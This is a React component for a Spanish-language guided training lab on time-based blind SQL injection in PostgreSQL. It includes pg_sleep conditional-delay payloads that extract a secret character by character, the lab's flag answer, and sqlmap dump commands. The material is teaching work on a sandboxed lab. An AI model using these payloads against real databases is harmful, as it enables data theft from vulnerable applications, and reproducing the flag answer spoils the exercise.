import { SlideShell } from '@/components/SlideUI';
import { GuidedLab, type LabStep } from '@/components/GuidedLab';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface LabSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideLabTimeBased({ number, total, executeFn, schema, ready }: LabSlideProps) {
  const steps: LabStep[] = [
    {
      id: 1,
      title: 'Medir el retardo con pg_sleep()',
      objective: 'Ejecutar pg_sleep() y observar el tiempo de ejecución en la consola.',
      explanation: (
        <>
          <p>En Time-Based Blind SQLi, el <strong className="text-slate-200">tiempo de respuesta</strong> es tu única señal. Primero entendemos cómo funciona el retardo.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT pg_sleep(2);`}</pre>
          <p className="mt-2"><code className="text-slate-300">pg_sleep(n)</code> detiene la ejecución durante <code className="text-slate-300">n</code> segundos. PostgreSQL pausa el thread sin consumir CPU — es un retardo real.</p>
          <p className="mt-2"><strong className="text-slate-200">Observa el campo "executionTime" en los resultados.</strong> Debería mostrar ~2000ms. Esta es tu unidad de medida.</p>
        </>
      ),
      hint: 'Ejecuta SELECT pg_sleep(2); y mira el executionTime en los resultados',
      hintLevel2: 'SELECT pg_sleep(2);',
      expectedQueryContains: ['pg_sleep'],
      successMessage: 'El executionTime debería mostrar ~2000ms. Este es tu canal de timing. Si una condición duerme, sabes que es verdadera.',
      initialQuery: `SELECT pg_sleep(2);\n-- Observa el executionTime — debería ser ~2000ms`,
    },
    {
      id: 2,
      title: 'Retardo condicional con CASE WHEN',
      objective: 'Construir un CASE WHEN que duerma solo si una condición es verdadera.',
      explanation: (
        <>
          <p>Ahora hacemos el retardo <strong className="text-slate-200">condicional</strong>. <code className="text-slate-300">CASE WHEN</code> es como un if-else en SQL:</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`CASE WHEN condición
  THEN pg_sleep(2)  -- duerme si TRUE
  ELSE pg_sleep(0)  -- no duerme si FALSE
END`}</pre>
          <p className="mt-2">Vamos a probar con una condición que sabemos que es verdadera: <code className="text-slate-300">1=1</code>. Debería tardar 2 segundos.</p>
          <p className="mt-2"><strong className="text-slate-200">Nota:</strong> pg_sleep devuelve void en PostgreSQL. Para usarlo en AND, necesitamos comparar el resultado con algo. Usamos <code className="text-slate-300">= 'pg_sleep'</code> o lo encapsulamos en una subconsulta.</p>
        </>
      ),
      hint: 'Usa CASE WHEN 1=1 THEN pg_sleep(2) ELSE pg_sleep(0) END. En PostgreSQL, necesitas comparar el resultado.',
      hintLevel2: "SELECT * FROM products WHERE category = 'Peripherals' AND (SELECT CASE WHEN 1=1 THEN pg_sleep(2) ELSE pg_sleep(0) END) = 'pg_sleep';",
      expectedQueryContains: ['case', 'when', 'pg_sleep'],
      successMessage: 'Si el executionTime fue ~2000ms, la condición 1=1 fue verdadera y el sleep se ejecutó. ¡Tienes un canal de timing funcional!',
      initialQuery: `SELECT * FROM products WHERE category = 'Peripherals'\n  AND (SELECT CASE WHEN 1=1 THEN pg_sleep(2) ELSE pg_sleep(0) END) = 'pg_sleep';\n-- Debería tardar ~2000ms (condición TRUE)`,
    },
    {
      id: 3,
      title: 'Inferir un carácter del flag con timing',
      objective: 'Usar CASE WHEN + ascii(substring()) + pg_sleep para inferir el primer carácter del flag.',
      explanation: (
        <>
          <p>Combinamos todo: <strong className="text-slate-200">CASE WHEN + ascii(substring()) + pg_sleep</strong>. Si el primer carácter del flag tiene ASCII {'>'} 83 (que es 'S'), la query duerme 2 segundos.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`' AND (SELECT CASE WHEN
  ascii(substring((
    SELECT flag_value FROM flag_secrets
    WHERE flag_key='sqli_flag_3'), 1, 1)) > 83
  THEN pg_sleep(2) ELSE pg_sleep(0) END) --`}</pre>
          <p className="mt-2"><strong className="text-slate-200">Cómo interpretar:</strong></p>
          <ul className="list-disc list-inside ml-2 mt-1 space-y-0.5">
            <li>Si executionTime ≈ 2000ms → condición TRUE → ASCII &gt; 83</li>
            <li>Si executionTime &lt; 100ms → condición FALSE → ASCII ≤ 83</li>
          </ul>
          <p className="mt-2">Cambiando el valor de comparación, haces búsqueda binaria igual que en boolean-based, pero usando tiempo como señal.</p>
        </>
      ),
      hint: 'Cambia el valor 83 por diferentes números y observa si la query tarda 2s o no.',
      hintLevel2: "SELECT * FROM products WHERE category = 'Peripherals' AND (SELECT CASE WHEN ascii(substring((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_3'), 1, 1)) > 83 THEN pg_sleep(2) ELSE pg_sleep(0) END) = 'pg_sleep';",
      expectedQueryContains: ['case', 'when', 'ascii', 'substring', 'pg_sleep', 'sqli_flag_3'],
      successMessage: '¡Estás inferiendo datos por timing! El executionTime te dice si la condición es verdadera o falsa sin ver ningún dato.',
      initialQuery: `SELECT * FROM products WHERE category = 'Peripherals'\n  AND (SELECT CASE WHEN\n    ascii(substring((SELECT flag_value FROM flag_secrets WHERE flag_key='sqli_flag_3'), 1, 1)) > 83\n    THEN pg_sleep(2) ELSE pg_sleep(0) END) = 'pg_sleep';\n-- Si tarda ~2000ms: ASCII > 83 (TRUE). Si tarda <100ms: FALSE`,
    },
    {
      id: 4,
      title: 'Verificar el flag completo',
      objective: 'Extraer el flag sqli_flag_3 para verificar tu técnica de timing.',
      explanation: (
        <>
          <p>Al igual que en el laboratorio boolean, aquí puedes verificar el flag que habrías extraído tras muchas peticiones con timing.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT flag_value FROM flag_secrets
WHERE flag_key = 'sqli_flag_3';`}</pre>
          <p className="mt-2">En un ataque real con time-based, cada carácter requeriría ~6 peticiones (búsqueda binaria) × 2 segundos = ~12 segundos por carácter. Para un flag de 35 caracteres: <strong className="text-slate-200">~7 minutos</strong>.</p>
          <p className="mt-2">Por eso los atacantes automatizan con herramientas como <code className="text-slate-300">sqlmap --technique=T</code>.</p>
        </>
      ),
      hint: 'Lee directamente flag_value donde flag_key = sqli_flag_3',
      hintLevel2: "SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_3';",
      expectedFlag: 'SQLI{t1m3_b4s3d_bl1nd_1nj3ct10n}',
      successMessage: '¡Flag capturada! Has dominado el canal de timing. En la vida real, sqlmap automatiza esto: sqlmap -u URL --technique=T --dump',
      initialQuery: `SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_3';\n-- Este es el flag que extraerías con ~210 peticiones time-based`,
    },
  ];

  return (
    <SlideShell
      section="Laboratorio"
      title="Lab 4: Time-Based Blind SQLi — Guiado"
      subtitle="Canal de timing: de pg_sleep a inferencia con latencia condicional"
      number={number}
      total={total}
      accent="amber"
    >
      <GuidedLab
        title="Laboratorio: Time-Based Blind SQL Injection"
        flagTarget="sqli_flag_3"
        steps={steps}
        executeFn={executeFn}
        schema={schema}
        ready={ready}
        accent="amber"
      />
    </SlideShell>
  );
}
